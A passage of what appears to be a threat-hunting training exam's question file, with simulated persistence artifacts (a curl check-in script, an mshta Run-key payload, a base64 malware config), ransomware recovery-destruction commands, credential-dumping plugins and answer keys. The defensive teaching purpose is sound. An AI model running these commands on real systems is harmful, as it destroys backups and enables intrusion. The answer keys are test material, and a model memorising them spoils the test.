        "Catalogue the persistence mechanisms on both hosts and recover the rendezvous token embedded in the Windows Run-key payload.",
      format: "rtd{snake_case_words}",
      practical: {
        brief:
          "Two hosts are in scope for a persistence sweep: this Linux app server (cron and systemd) and Windows endpoint WKS-1187, whose exported registry hives were pushed to the artifact collector. You are on the Linux server as the hunter; the collector is reachable over SSH.",
        task:
          "Catalogue the persistence mechanisms on both hosts and recover the rendezvous token embedded in the Windows Run-key payload.",
        format: "rtd{snake_case_words}",
        env: {
          host: "srv-app03",
          user: "hunter",
          os: "Ubuntu 22.04 (application server)",
          motd: "NORDWIND LOGISTICS — srv-app03 — persistence hunt in progress",
          files: {
            "/home/hunter/README.txt":
              "HUNT NW-1187/APP03 — persistence sweep\n" +
              "=======================================\n" +
              "Scope, two hosts:\n" +
              "  1. THIS server (srv-app03, Linux). Check cron and the systemd\n" +
              "     units. One enabled unit runs as root and survives reboot.\n" +
              "     (systemctl status metrics-agent works for the archived units.)\n" +
              "  2. WKS-1187 (Windows). The forensic registry exports live on the\n" +
              "     artifact collector:\n" +
              "         ssh hunter@wks-collect\n" +
              "     Exports are under /srv/exports/wks-1187/.\n" +
              "\n" +
              "Objective: catalogue every mechanism, then recover the rendezvous\n" +
              "token embedded in the WINDOWS Run-key payload (that token is the\n" +
              "standard rtd{...} submission).",
            "/etc/crontab":
              "SHELL=/bin/sh\n" +
              "PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n" +
              "# m h dom mon dow user  command\n" +
              "17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly\n" +
              "47 6    * * 7   root    test -x /usr/sbin/anacron || run-parts --report /etc/cron.weekly\n" +
              "52 6    1 * *   root    test -x /usr/sbin/anacron || run-parts --report /etc/cron.monthly",
            "/etc/cron.d/backup-runner":
              "# nightly packaging backup (owned by app team, ticket APP-3312)\n" +
              "30 2 * * * root /opt/backup/run.sh",
            "/opt/backup/run.sh":
              "#!/bin/bash\n" +
              "# APP-3312: nightly config packaging (benign, reviewed 2025-01-20)\n" +
              "tar czf /var/backups/app-config.tgz /etc/app/ 2>/dev/null\n" +
              "logger -t backup \"app config packaged\"",
            "/etc/systemd/system/metrics-agent.service":
              "[Unit]\n" +
              "Description=Metrics collection agent\n" +
              "After=network-online.target\n" +
              "\n" +
              "[Service]\n" +
              "Type=simple\n" +
              "ExecStart=/opt/metrics/.collector\n" +
              "Restart=always\n" +
              "RestartSec=30\n" +
              "User=root\n" +
              "\n" +
              "[Install]\n" +
              "WantedBy=multi-user.target",
            "/opt/metrics/.collector":
              "#!/bin/bash\n" +
              "# metrics agent — NO ticket reference, owner unknown, mtime 2025-03-02 03:14\n" +
              "curl -sSk https://metrics-updates.nordwind-cdn.example/collector/v1/checkin \\\n" +
              "  -d \"host=srv-app03\" -d \"key=NW-APP03-7731\" >/dev/null\n" +
              "exec /usr/local/bin/metricsd --foreground",
            "/home/hunter/.bash_history":
              "cat /etc/crontab\n" +
              "ls /etc/cron.d/\n" +
              "ls /etc/systemd/system/\n" +
              "systemctl status metrics-agent\n" +
              "ssh hunter@wks-collect",
          },
          commands: {
            "systemctl status metrics-agent":
              "● metrics-agent.service - Metrics collection agent\n" +
              "     Loaded: loaded (/etc/systemd/system/metrics-agent.service; enabled; preset: enabled)\n" +
              "     Active: active (running) since Sun 2025-03-02 03:14:22 UTC; 9 days ago\n" +
              "   Main PID: 941 (metricsd)\n" +
              "      Tasks: 4 (limit: 4519)\n" +
              "     Memory: 12.4M\n" +
              "        CPU: 4min 11.234s\n" +
              "     CGroup: /system.slice/metrics-agent.service\n" +
              "             └─941 /usr/local/bin/metricsd --foreground\n" +
              "\n" +
              "Mar 02 03:14:22 srv-app03 (hidden)[941]: collector checkin ok",
          },
          systems: [
            {
              host: "wks-collect",
              user: "hunter",
              os: "Ubuntu 22.04 (forensic artifact collector)",
              motd: "wks-collect — endpoint forensic exports (read-only)",
              files: {
                "/srv/exports/wks-1187/README.txt":
                  "WKS-1187 forensic exports (acquired 2025-03-11 22:40Z)\n" +
                  "  NTUSER.DAT.txt — HKCU export for user b.keller\n" +
                  "  SOFTWARE.txt   — HKLM-SOFTWARE export (Run keys, services)\n" +
                  "Run-key autostart entries are the priority for this case.",
                "/srv/exports/wks-1187/NTUSER.DAT.txt":
                  "[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\n" +
                  "\"OneDriveSync\"=\"mshta.exe http://10.44.19.7/oad?k=rtd{runkey_registry_pivot}\"\n" +
                  "\"SteamBoot\"=\"C:\\\\Users\\\\b.keller\\\\AppData\\\\Local\\\\steamhelper\\\\steamboot.exe -q\"",
                "/srv/exports/wks-1187/SOFTWARE.txt":
                  "[HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run]\n" +
                  "\"IgfxTray\"=\"igfxtray.exe\"\n" +
                  "\"NvBackend\"=\"\\\"C:\\\\Program Files (x86)\\\\NVIDIA Corporation\\\\Update Core\\\\NvBackend.exe\\\"\"\n" +
                  "\n" +
                  "[HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce]\n" +
                  "\"UninstallCleanup\"=\"C:\\\\Windows\\\\system32\\\\cleanmgr.exe /t\"",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{runkey_registry_pivot}"],
        explain:
          "On the Linux side the sweep finds the enabled root systemd unit (metrics-agent.service) executing an undocumented /opt/metrics/.collector — the classic enabled + ExecStart + User=root persistence triad — while the cron entries resolve to the documented, ticketed backup job. On the Windows side, the HKCU Run key for b.keller contains a mshta.exe autostart whose URL parameter embeds the rendezvous token. Enumerating autostart surfaces across BOTH operating systems and separating ticketed from unticketed entries is the standard persistence-hunt workflow.",
      },
    },
    // ---- Q36 kql leftanti ----
    {
      idx: 36,
      type: "mcq",
      domain: "Sigma & KQL Hunting",
      points: 10,
      prompt:
        "Hunt goal: find every binary that executed on WKS-2210 but on NO other host in the fleet (last 30 days). Which KQL shape expresses that?",
      options: [
        "DeviceProcessEvents | summarize dcount(DeviceName) by FileName | where dcount_DeviceName == 1 — this lists binaries that ran on exactly one host, but not necessarily WKS-2210.",
        "DeviceProcessEvents | where DeviceName == 'WKS-2210' | distinct FileName | join kind=leftanti (DeviceProcessEvents | where DeviceName != 'WKS-2210' | distinct FileName) on FileName — leftanti keeps left-side rows with no match on the right, i.e. binaries unique to the target host.",
        "DeviceProcessEvents | where DeviceName == 'WKS-2210' | join kind=inner (DeviceProcessEvents) on FileName — an inner self-join returns the intersection, the exact opposite of the goal.",
        "DeviceProcessEvents | summarize count() by FileName | where count_ == 1 | where FileName has 'exe' — count counts executions, not host spread, and multi-run unique binaries are missed.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "leftanti (and rightanti) is the set-difference join: rows from the left that find no partner on the right. Subtracting the fleet's FileName set from the target host's set yields exactly 'ran here, nowhere else' — the rare-binary hunt that catches one-off tooling. Option A is close but answers a different question (any single-host binary, any host), and the inner join returns the intersection instead of the difference.",
      },
    },
    // ---- Q37 detonation controls multi ----
    {
      idx: 37,
      type: "multi",
      domain: "Malware Analysis",
      points: 10,
      prompt:
        "You are writing the detonation SOP for the malware lab. Select every control that is a recognized safe-detonation practice (select all that apply).",
      options: [
        "Detonate in an isolated VM with host-only or simulated networking (e.g. INetSim/FakeNet-NG) so C2 traffic is answered without leaving the lab.",
        "Detonate on a corporate laptop behind the production proxy to observe the sample's 'real' network behavior.",
        "Snapshot the VM before each run and revert after, so every detonation starts from a known state.",
        "Disable shared folders, clipboard sharing and remove any real credentials from the analysis VM before detonation.",
        "Skip local detonation and rely on public multi-scanner reports for anything suspicious.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 3],
        explain:
          "Isolation, repeatability and containment are the three pillars: simulated networks answer the malware's calls (revealing its behavior) without contacting real infrastructure; snapshots make runs comparable; and cutting shares/credentials prevents the sample from trivially escaping or harvesting lab secrets. Detonating on production equipment exposes the enterprise to exactly the compromise you are studying, and public sandboxes both leak victim-relevant samples to third parties and tip off operators monitoring their infrastructure.",
      },
    },
    // ---- Q38 canary for kerberoasting ----
    {
      idx: 38,
      type: "mcq",
      domain: "Purple Team Operations",
      points: 10,
      prompt:
        "You want a canary that specifically detects kerberoasting attempts in your domain. Which deployment is the right one?",
      options: [
        "A fake SMB share named BACKUP$ with world-readable decoy archives.",
        "A honey file named passwords.xlsx on a finance share.",
        "A decoy VPN concentrator hostname registered in DNS.",
        "Decoy service accounts with registered SPNs, long random passwords and no legitimate use — any Kerberos TGS request (EID 4769) for their SPNs is roasting by definition, because no legitimate process ever requests tickets for them.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Kerberoasting works by requesting service tickets for SPN-backed accounts and cracking them offline. If you plant SPN accounts that no service actually uses, the ONLY actor who will ever request a TGS for them is someone enumerating roastable accounts — a near-zero-false-positive tripwire wired straight into 4769 telemetry. The other canaries detect completely different behaviors (share enumeration, file access, scanning).",
      },
    },
    // ---- Q39 SCENARIO spray counting ----
    {
      idx: 39,
      type: "scenario",
      domain: "Telemetry & Logging",
      points: 20,
      prompt:
        "HANDS-ON — authentication analytics: quantify the spray before the win.",
      scenario: {
        brief:
          "The DC's Security log caught a credential attack in progress this morning. Before writing the incident timeline you need the exact blast radius of the spray phase.",
        artifacts: [
          {
            name: "dc01 Security log excerpt (09:14–09:15Z)",
            body:
              "09:14:02  4771  pre-auth failed  a.becker    10.66.19.44\n" +
              "09:14:03  4771  pre-auth failed  c.nowak     10.66.19.44\n" +
              "09:14:03  4771  pre-auth failed  d.hoffmann  10.66.19.44\n" +
              "09:14:04  4771  pre-auth failed  e.wagner    10.66.19.44\n" +
              "09:14:04  4771  pre-auth failed  f.schulz    10.66.19.44\n" +
              "09:14:05  4771  pre-auth failed  g.kruger    10.66.19.44\n" +
              "09:14:05  4771  pre-auth failed  h.weber     10.66.19.44\n" +
              "09:14:06  4771  pre-auth failed  i.bauer     10.66.19.44\n" +
              "09:14:06  4771  pre-auth failed  a.becker    10.66.19.44\n" +
              "09:14:07  4771  pre-auth failed  j.mertens   10.66.19.44\n" +
              "09:14:07  4771  pre-auth failed  k.lehmann   10.66.19.44\n" +
              "09:14:08  4771  pre-auth failed  l.fischer   10.66.19.44\n" +
              "09:14:12  4771  pre-auth failed  m.schmidt   10.66.19.44\n" +
              "09:14:13  4768  TGT requested    m.schmidt   10.66.19.44  (SUCCESS, etype 0x12)\n" +
              "09:14:14  4624  logon type 3     m.schmidt   WKS-4412  (Kerberos)",
          },
        ],
        task:
          "How many DISTINCT accounts failed Kerberos pre-authentication before the first successful TGT request? (Note: at least one account appears twice.)",
        format: "A number, e.g. 7",
      },
      answer: {
        type: "input",
        accepted: ["12", "twelve", "12 accounts"],
        explain:
          "There are 13 failure lines but a.becker appears twice (09:14:02 and 09:14:06), so the distinct-account count is 12: a.becker, c.nowak, d.hoffmann, e.wagner, f.schulz, g.kruger, h.weber, i.bauer, j.mertens, k.lehmann, l.fischer and m.schmidt — the last of whom then succeeds, making m.schmidt the pivot account for the whole investigation. Spray analytics must always deduplicate by account before counting, or the blast radius is overstated.",
      },
    },
    // ---- Q40 sub-technique precision ----
    {
      idx: 40,
      type: "mcq",
      domain: "MITRE ATT&CK Mapping",
      points: 10,
      prompt:
        "A junior analyst mapped the observed command\n`Set-MpPreference -DisableRealtimeMonitoring $true` to T1562.002. Is that mapping correct?",
      options: [
        "Off by one sub-technique: disabling security-tooling like Defender is T1562.001 (Impair Defenses: Disable or Modify Tools); T1562.002 is specifically Disable Windows Event Logging — what got impaired (tools vs logging) decides the sub-technique.",
        "Yes — T1562.002 is exactly this command.",
        "Wrong family — this is T1070.001 Indicator Removal: Clear Windows Event Logs.",
        "Wrong tactic — impairing defenses maps to T1485 Data Destruction.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Both T1562.001 and T1562.002 live under Impair Defenses (Defense Evasion), but the split is by target: .001 disables or modifies TOOLS (AV/EDR/Defender preferences), .002 disables LOGGING (audit policy, event log service). T1070.001 is clearing already-collected logs, and T1485 is destruction of data. Sub-technique precision is not pedantry here — your coverage matrix queries it, and a wrong tag silently misreports where you're blind.",
      },
    },
    // ---- Q41 stacking discipline ----
    {
      idx: 41,
      type: "mcq",
      domain: "Threat Hunting Methodology",
      points: 10,
      prompt:
        "A 90-day stacking query over fleet process data returns, among thousands of common pairs:\n\n" +
        "    FileName      InitiatingProcessFileName    count_\n" +
        "    pythonw.exe   explorer.exe                 38412\n" +
        "    mscorsvw.exe  ngentask.exe                  9011\n" +
        "    setup.exe     sms_agent.exe                 6124\n" +
        "    inv.exe       Teamviewer_Service.exe           1\n\n" +
        "What is the correct next move?",
      options: [
        "Escalate immediately — a count of 1 is proof of compromise.",
        "Treat it as a lead, not a conclusion: pull the full records behind the outlier (paths, command line, hash, signer), establish whether the TeamViewer host has a business reason, and only then decide — stacking surfaces statistical anomalies, and rare-but-benign software installs absolutely exist.",
        "Add inv.exe to the enterprise blocklist and close the hunt as resolved.",
        "Discard the row — anything with count 1 is noise by definition.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Stacking (rare pairs, long-tail analysis) is lead generation, not adjudication: its job is to compress millions of events into a handful of human-reviewable outliers. The next step is always enrichment of the outlier's full context. Auto-escalating buries the SOC in rare-but-benign events, blocklisting without analysis creates self-inflicted outages, and discarding one-offs throws away the highest-value rows the method produces.",
      },
    },
    // ---- Q42 SCENARIO beacon interval ----
    {
      idx: 42,
      type: "scenario",
      domain: "Sigma & KQL Hunting",
      points: 20,
      prompt:
        "HANDS-ON — temporal analysis: extract the beacon cadence for a threshold rule.",
      scenario: {
        brief:
          "A device's network telemetry shows repeated connections to the same endpoint. You are writing a periodicity detection and need the dominant interval a human should verify by hand first.",
        artifacts: [
          {
            name: "DeviceNetworkEvents excerpt (one device, one RemoteUrl)",
            body:
              "Timestamp (UTC)                 RemoteUrl\n" +
              "2025-03-11T09:20:31Z            https://cdn-metrics.example/a\n" +
              "2025-03-11T09:23:41Z            https://cdn-metrics.example/a\n" +
              "2025-03-11T09:26:51Z            https://cdn-metrics.example/a\n" +
              "2025-03-11T09:30:01Z            https://cdn-metrics.example/a\n" +
              "2025-03-11T09:33:11Z            https://cdn-metrics.example/a\n" +
              "2025-03-11T09:36:21Z            https://cdn-metrics.example/a\n" +
              "2025-03-11T09:41:21Z            https://cdn-metrics.example/a\n" +
              "2025-03-11T09:44:31Z            https://cdn-metrics.example/a",
          },
        ],
        task:
          "Compute the DOMINANT beacon interval in seconds (the interval that should anchor the threshold rule; one outlier gap exists).",
        format: "A number of seconds, e.g. 60",
      },
      answer: {
        type: "input",
        accepted: ["190", "190s", "190 seconds"],
        explain:
          "Deltas are 190s, 190s, 190s, 190s, 190s, 300s, 190s — the 300s gap (09:36:21→09:41:21) is the outlier (a missed check-in, retry backoff or logging hiccup), and the dominant interval is 190 seconds. That is why beacon analytics are built on median/mode rather than mean (the outlier drags the mean to ~204s) and why real implants add jitter: a fixed 190s cadence is exactly what periodicity detectors such as interval-variance analytics key on.",
      },
    },
    // ---- Q43 prefetch vs shimcache ----
    {
      idx: 43,
      type: "mcq",
      domain: "Digital Forensics",
      points: 10,
      prompt:
        "On a Windows 10 endpoint, what does Prefetch give you that ShimCache (AppCompatCache) does not?",
      options: [
        "File existence and last-modified order for every file on the volume.",
        "The SHA1 of every executed binary.",
        "Evidence of execution: last run times (up to 8 on Win10+), the volumes the binary touched, and the files/modules it loaded — ShimCache only proves a file existed on the system, never that it ran.",
        "Network connections opened by the executable.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "ShimCache is an application-compatibility trace: it records file paths (with last-modified times, in order) as the system encountered them — existence, not execution. Prefetch is an execution accelerator cache: a .pf file exists only because Windows ran the binary, and it stores up to the last eight run timestamps, referenced volumes and a module list. The SHA1 claim belongs to Amcache, and neither artifact records network activity.",
      },
    },
    // ---- Q44 ransomware impairment emulation ----
    {
      idx: 44,
      type: "mcq",
      domain: "Purple Team Operations",
      points: 10,
      prompt:
        "You are emulating the impairment phase of a ransomware intrusion (T1490 Inhibit System Recovery) against a lab domain. Which command triad matches the canonical technique procedures?",
      options: [
        "cipher /w C:\\ plus sdelete -p 3 plus cipher /e /s — free-space wiping and certificate cleanup.",
        "wevtutil cl System plus wevtutil cl Security plus wevtutil cl Application — clearing all event logs.",
        "taskkill /IM wininit.exe plus shutdown /r /t 0 plus reg delete HKLM\\SYSTEM\\CurrentControlSet — forced reboot and hive damage.",
        "vssadmin delete shadows /all /quiet, bcdedit /set recoveryenabled No, and wbadmin delete catalog — destroying shadow copies, disabling startup repair and wiping the backup catalog are the canonical Inhibit System Recovery procedures.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "T1490's procedure list is dominated by exactly those three moves: deleting volume shadow copies (vssadmin delete shadows or wmic shadowcopy delete), turning off Windows Recovery Environment boot (bcdedit), and erasing the Windows Server Backup catalog (wbadmin). Log clearing is T1070.001/T1562.002 (different technique, different detections), free-space wiping maps to Indicator Removal, and killing wininit is just sabotage. In the lab you run these against disposable snapshots precisely because they are destructive.",
      },
    },
    // ---- Q45 PRACTICAL malware config extraction ----
    {
      idx: 45,
      type: "practical",
      domain: "Malware Analysis",
      points: 30,
      prompt: "IN-CONSOLE LAB — quarantined downloader config extraction.",
      brief:
        "The mail gateway quarantined a downloader sample (case NW-3310) and the RE team's analysis workstation is yours for the shift. Samples live on the air-gapped sample vault, a separate host reachable over SSH; the RE workflow notes on this workstation explain how the family stores its configuration.",
      task:
        "Pull the sample's strings on the vault, decode the embedded configuration blob, and submit the build token from the decoded config.",
      format: "rtd{snake_case_words}",
      practical: {
        brief:
          "The mail gateway quarantined a downloader sample (case NW-3310) and the RE team's analysis workstation is yours for the shift. Samples live on the air-gapped sample vault, a separate host reachable over SSH; the RE workflow notes on this workstation explain how the family stores its configuration.",
        task:
          "Pull the sample's strings on the vault, decode the embedded configuration blob, and submit the build token from the decoded config.",
        format: "rtd{snake_case_words}",
        env: {
          host: "malware-lab",
          user: "rem",
          os: "Ubuntu 22.04 (RE workstation)",
          motd: "malware-lab — reverse engineering workstation (simulated, air-gapped)",
          files: {
            "/home/rem/README.md":
              "# CASE NW-3310 — quarantined downloader\n" +
              "\n" +
              "The sample is quarantined on the SAMPLE VAULT, not this workstation:\n" +
              "    ssh analyst@vault-01\n" +
              "Samples live under /samples/quarantine/ on the vault.\n" +
              "\n" +
              "RE workflow for this family (see notes/family-notes.md):\n" +
              "  1. strings <sample>            — static strings (find the CFG: marker)\n" +
              "  2. base64 -d <blob>            — decode the base64 blob that follows\n" +
              "                                   the CFG: marker (the blob is one line)\n" +
              "The decoded config carries the build token. Submit the token as-is.",
            "/home/rem/notes/family-notes.md":
              "# Family 'CACHEKEEPER' (internal name)\n" +
              "- small 64-bit PE downloader (~90KB), seen 2025-03 on logistics targets\n" +
              "- configuration stored as a single base64 line right after the 'CFG:'\n" +
              "  marker near the end of the file\n" +
              "- check-in over HTTPS, 45s sleep, 20% jitter\n" +
              "- tokens in configs follow the standard rtd{...} shape",
            "/home/rem/.bash_history":
              "ssh analyst@vault-01\n" +
              "strings /samples/quarantine/updater.bin\n" +
              "base64 -d aHR0cHM6",
            "/home/rem/cases.md":
              "# RE desk case tracker (week 11)\n" +
              "- NW-3291: invoice macro, commodity stealer — CLOSED (config extracted)\n" +
              "- NW-3310: quarantined downloader 'updater.bin' — IN PROGRESS (you)\n" +
              "- NW-3312: suspicious browser extension — queued for tomorrow\n" +
              "Escalate anything with a build token to the CTI desk same-day.",
            "/var/log/rem-shift.log":
              "2025-03-11 07:58:01 shift start (rem)\n" +
              "2025-03-11 08:05:12 vault-01 intake sync — 1 new quarantine (updater.bin)\n" +
              "2025-03-11 08:31:40 detonation VM snapshot restored\n" +
              "2025-03-11 09:02:17 reminder: CFG blobs are one line, decode with base64 -d",
          },
          systems: [
            {
              host: "vault-01",
              user: "analyst",
              os: "Ubuntu 22.04 (sample vault)",
              motd: "vault-01 — quarantined samples (all malware here is simulated)",
              files: {
                "/samples/quarantine/README.txt":
                  "VAULT intake log\n" +
                  "  updater.bin  — case NW-3310, quarantined 2025-03-11\n" +
                  "  SHA256 at intake: 6f2d44a1c9e8\n" +
                  "Detonation is only permitted on malware-lab VMs, never on the vault.",
                "/samples/quarantine/updater.bin":
                  "MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00\xb8\x00\x00\x00\n" +
                  "!This program cannot be run in DOS mode.\n" +
                  "RichPE header noise .........................\n" +
                  ".text .... rdata .... data .... pdata ....\n" +
                  "KERNEL32.dll\n" +
                  "WinHttpOpen\n" +
                  "WinHttpConnect\n" +
                  "WinHttpSendRequest\n" +
                  "CFG:aHR0cHM6Ly9jZG4tY2FjaGUubm9yZHdpbmQtbG9naXN0aWNzLmV4YW1wbGUvZwpzbGVlcD00NQpqaXR0ZXI9MjAKa2V5PTlmM2EKYnVpbGQ9cnRke2I2NF9jb25maWdfZGVjb2RlZH0K\n" +
                  "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\n" +
                  "cachekeeper",
              },
              commands: {
                strings:
                  "!This program cannot be run in DOS mode.\n" +
                  "KERNEL32.dll\n" +
                  "WinHttpOpen\n" +
                  "WinHttpConnect\n" +
                  "WinHttpSendRequest\n" +
                  "CFG:aHR0cHM6Ly9jZG4tY2FjaGUubm9yZHdpbmQtbG9naXN0aWNzLmV4YW1wbGUvZwpzbGVlcD00NQpqaXR0ZXI9MjAKa2V5PTlmM2EKYnVpbGQ9cnRke2I2NF9jb25maWdfZGVjb2RlZH0K\n" +
                  "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\n" +
                  "cachekeeper",
                "base64 -d":
                  "https://cdn-cache.nordwind-logistics.example/g\n" +
                  "sleep=45\n" +
                  "jitter=20\n" +
                  "key=9f3a\n" +
                  "build=rtd{b64_config_decoded}",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{b64_config_decoded}"],
        explain:
          "strings surfaces the CFG: marker followed by a single base64 line; decoding it yields the plaintext config — C2 URL, sleep/jitter values, key and the build token. Extracting the config (rather than reversing the whole binary) is the fastest path to detection-relevant intelligence: the C2 endpoint feeds network rules, the sleep/jitter pair feeds beaconing analytics, and the build token links this sample to other sightings.",
      },
    },
    // ---- Q46 base64offset modifier ----
    {
      idx: 46,
      type: "mcq",
      domain: "Detection Engineering",
      points: 10,
      prompt:
        "A SigmaHQ rule contains:\n\n" +
        "    detection:\n" +
        "      selection:\n" +
        "        CommandLine|base64offset|contains:\n" +
        "          - 'http://'\n" +
        "          - 'IEX'\n\n" +
        "What does the base64offset modifier actually do?",
      options: [
        "It re-encodes the plain-text fragments into base64 at every possible character offset (base64 alignment shifts), so the rule matches those fragments inside base64-encoded command lines without hand-writing variants — the standard trick for hunting -EncodedCommand PowerShell.",
        "It base64-decodes the CommandLine field in the event before matching, so the rule must supply base64 values.",
        "It restricts matching to command lines that are entirely base64 and decode exactly to the rule value.",
        "It converts the rule value to UTF-16LE before comparison.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The same plain text produces different base64 output depending on where it sits in the encoding stream, so a single encoded form of 'http://' would miss most blobs. base64offset|contains generates all offset variants of the plain string and matches them as substrings of the encoded field — no decoding of events, no hand-encoding of the rule. The UTF-16LE caveat is real but belongs to you: PowerShell -EncodedCommand input is UTF-16LE base64, so the modifier's variants only catch it when the pipeline accounts for that encoding.",
      },
    },
    // ---- Q47 hunt hypothesis multi ----
    {
      idx: 47,
      type: "multi",
      domain: "Threat Hunting Methodology",
      points: 10,
      prompt:
        "Which of these are properties of a STRONG hunt hypothesis? (select all that apply)",
      options: [
        "It is testable against telemetry you actually collect today, with named data sources.",
        "It is guaranteed to produce at least one alert by the end of the hunt.",
        "It is scoped — a defined environment slice and time window, not 'scan everything'.",
        "It must enumerate every host in the enterprise to be valid.",
        "It is anchored to a concrete adversary behavior (a technique, a tradecraft pattern) rather than a bare indicator.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 4],
        explain:
          "A hunt hypothesis is a falsifiable question: 'adversaries do X (behavior), we can observe it in sources Y and Z, within window W — is there evidence?' Testability against real telemetry, scoping, and behavior anchoring are what make it answerable and reusable. Hypotheses are allowed to return 'no evidence' (that is a result, not a failure), and 'scan every host' is a resource plan, not a hypothesis.",
      },
    },
    // ---- Q48 auditd execve ----
    {
      idx: 48,
      type: "mcq",
      domain: "Telemetry & Logging",
      points: 10,
      prompt:
        "A Linux fleet ships this auditd configuration:\n\n" +
        "    -w /etc/passwd -p wa -k identity\n" +
        "    -w /etc/sudoers -p wa -k scope\n" +
        "    -a always,exit -F arch=b64 -S openat -k files\n\n" +
        "Command-line hunting on this fleet finds NO process-execution records anywhere. Which rule is missing?",
      options: [
        "-w /var/log/auth.log -p wa -k authlog — without it authentication events are dropped.",
        "-a always,exit -F arch=b64 -S execve -k exec — a syscall rule capturing every execve (plus the arch=b32 variant on mixed fleets); the shipped rules watch file writes and openat, none of which produce process-execution records.",
        "-a never,exit -F arch=b64 -S execve -k exec — suppression rules are required for exec to log.",
        "-w /proc -p x -k proc — watching /proc enables process telemetry.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "execve is the syscall that turns a process into a new program, and it is the only auditd event that reliably answers 'what executed, with which arguments, by whom'. The -S execve rule (with both arch=b64 and arch=b32 variants, since a 32-bit binary on a 64-bit kernel generates b32 syscalls) is the foundation of Linux command-line hunting — every EDR-for-Linux agent essentially ships a smarter version of it.",
      },
    },
    // ---- Q49 SCENARIO coverage bookkeeping ----
    {
      idx: 49,
      type: "scenario",
      domain: "Purple Team Operations",
      points: 20,
      prompt:
        "HANDS-ON — interpret an atomic test's coverage result correctly.",
      scenario: {
        brief:
          "Exercise EX-88, test 3 of 6: DLL injection via LoadLibrary into notepad.exe. You have the harness log and the SIEM search you ran 15 minutes later. The coverage board must be updated with one verdict.",
        artifacts: [
          {
            name: "atomic harness output (test 3)",
            body:
              "[EX-88][Test 3] T1055.001 DLL injection via LoadLibrary\n" +
              "  target: WKS-2210   executor: powershell   correlation tag: EX-88-T3\n" +
              "  09:03:11  execution started\n" +
              "  09:03:11  remote thread created in target PID 4412 (expected behavior)\n" +
              "  09:03:11  payload DLL loaded: C:\\Users\\Public\\tmp\\inv.dll\n" +
              "  09:03:12  execution completed — exit 0",
          },
          {
            name: "SIEM search results (09:03:00–09:18:00, WKS-2210)",
            body:
              "rule PROC-INV-DLLLOAD:        no hits\n" +
              "rule PROC-CREATE-REMOTE-THREAD: no hits\n" +
              "Sysmon EID 8 (CreateRemoteThread): 1 event @ 09:03:11 — powershell.exe → notepad.exe (collected, no alert)\n" +
              "EDR prevention log: no blocks (test binaries allowlisted for EX-88 per exercise policy)",
          },
        ],
        task:
          "Which verdict belongs on the coverage board for this test?",
        format: "Pick one option.",
      },
      options: [
        "Executed with telemetry present but no detection — the EID 8 event reached the SIEM yet no rule consumed it; this is a true detection gap, distinct from a prevention gap (the EDR was deliberately allowlisted).",
        "Prevented — no attack materialized, so no coverage action is needed.",
        "Detected — the Sysmon EID 8 event exists in the SIEM, and event presence counts as detection.",
        "Test failed — exit code 0 means the injection never happened.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Coverage bookkeeping requires three separate columns: executed (yes — the harness log shows the full injection chain, exit 0 means success), prevented (no — the EDR was allowlisted by exercise policy, so prevention was not even tested), and detected (no — collection worked, EID 8 arrived, but neither rule fired on it). 'Event present' is telemetry, not detection: a detection is a named rule or alert that consumes the event. The gap ticket should cite the unconsumed EID 8 source.",
      },
    },
    // ---- Q50 volatility cachedump ----
    {
      idx: 50,
      type: "mcq",
      domain: "Memory Forensics",
      points: 10,
      prompt:
        "From a Windows 10 memory image you need the cached domain credentials the host stores for offline domain logon (the DCC2 hashes an attacker harvests for cracking). Which Volatility 3 plugin extracts them?",
      options: [
        "windows.hashdump — dumps local SAM account hashes only.",
        "windows.lsadump — dumps LSA secrets: DPAPI keys, service account passwords.",
        "windows.cachedump — walks the msv1_0 cached-domain-logon records in memory and dumps the DCC2 hashes for offline cracking.",
        "windows.netscan — recovers sockets and connections, not credentials.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Windows caches domain logon verifiers (MSCACHE/DCC2 hashes) so users can log on when the DC is unreachable; windows.cachedump finds and dumps them, and the hashes are then crackable offline. The sibling plugins split the credential surface: hashdump for local SAM accounts, lsadump for LSA secrets. For the defender this is the same material an attacker with LSASS/SYSTEM access obtains — which is why cached-credential exposure is a finding even without an active dump in the image.",
      },
    },
    // ---- Q51 c2 jitter ----
    {
      idx: 51,
      type: "mcq",
      domain: "Adversary Emulation",
      points: 10,
      prompt:
        "Your emulation harness beacons at exactly the same interval every cycle. A teammate insists on adding ±20% jitter before the exercise. What is the strongest technical reason?",
      options: [
        "It reduces the harness's CPU footprint on the target.",
        "It changes the TLS fingerprint enough to avoid JA3 matching.",
        "It is purely cosmetic — detection systems average out intervals anyway.",
        "Perfectly periodic check-ins are trivially detectable by periodicity analytics and look nothing like human-driven traffic — jitter stress-tests your temporal and statistical detections, and if your beaconing rule only fires on uniform intervals it will miss the real adversary.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Interval regularity is itself an observable: uniform beacons stick out in interval-variance and time-series analytics regardless of protocol or payload, and no legitimate user traffic is perfectly periodic. Real implant frameworks ship sleep+jitter for exactly this reason, so an emulation without jitter only validates your weakest, most signature-shaped detections. Jitter has no meaningful effect on CPU or JA3 hashes.",
      },
    },
